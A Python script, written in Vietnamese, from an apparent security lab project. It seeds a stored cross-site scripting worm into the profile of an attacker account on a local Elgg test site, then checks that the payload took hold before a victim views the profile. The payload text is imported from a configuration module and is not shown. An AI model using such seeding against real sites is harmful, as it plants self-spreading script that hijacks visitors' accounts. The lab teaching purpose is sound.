#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Cài payload worm vào Brief Description của tài khoản tấn công.

Chỉ chạy trong lab Elgg cục bộ của dự án này.

Ví dụ (PowerShell, tại thư mục repository):

    $env:LAB_PASSWORD = "<mật khẩu thử nghiệm>"
    python experiments/worm_live/tools/seed.py
    python experiments/worm_live/tools/seed.py --check
"""

import argparse
import sys

import lab_config as cfg


def verify(s):
    html = cfg.fetch_profile(s, cfg.ATTACKER["username"])
    has_payload = cfg.PAYLOAD in html or cfg.WORM_URL in html
    has_hack = cfg.HACK_MSG in html
    print("[=] Brief Description chứa payload : %s" % ("CÓ" if has_payload else "CHƯA"))
    print("[=] About me của tài khoản tấn công : %s (đúng: KHÔNG bị đổi)"
          % ("CÓ" if has_hack else "KHÔNG"))
    return has_payload and not has_hack


def main():
    parser = argparse.ArgumentParser(description="Cài payload vào Brief Description của tài khoản tấn công.")
    parser.add_argument("--check", action="store_true", help="chỉ kiểm tra, không ghi dữ liệu")
    args = parser.parse_args()

    print("[=] Lab        : %s" % cfg.BASE_URL)
    print("[=] Worm URL   : %s" % cfg.WORM_URL)
    print("[=] Tấn công   : %s (GUID %s)" % (cfg.ATTACKER["username"], cfg.ATTACKER["guid"]))
    print("[=] Payload    : %d / 250 ký tự" % len(cfg.PAYLOAD))
    print("[=] Nội dung   : %s" % cfg.PAYLOAD)

    if len(cfg.PAYLOAD) > 250:
        cfg.fail("Payload vượt quá 250 ký tự — Brief Description sẽ cắt mất thẻ script.")

    s = cfg.session()
    cfg.login(s, cfg.ATTACKER["username"])

    if not args.check:
        context = cfg.profile_edit_context(s, cfg.ATTACKER["username"])
        if context is None:
            cfg.fail("Không mở được trang sửa hồ sơ của %s." % cfg.ATTACKER["username"])
        cfg.submit_profile(s, context, cfg.PAYLOAD, None)
        print("[+] Đã gửi action profile/edit (chỉ đổi Brief Description).")

    ok = verify(s)
    if ok:
        print("[+] Sẵn sàng demo. Đăng nhập nạn nhân rồi mở hồ sơ %s." % cfg.ATTACKER["username"])
        return 0

    print("[-] Chưa đạt: payload chưa được lưu/không xuất hiện trong HTML hồ sơ.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
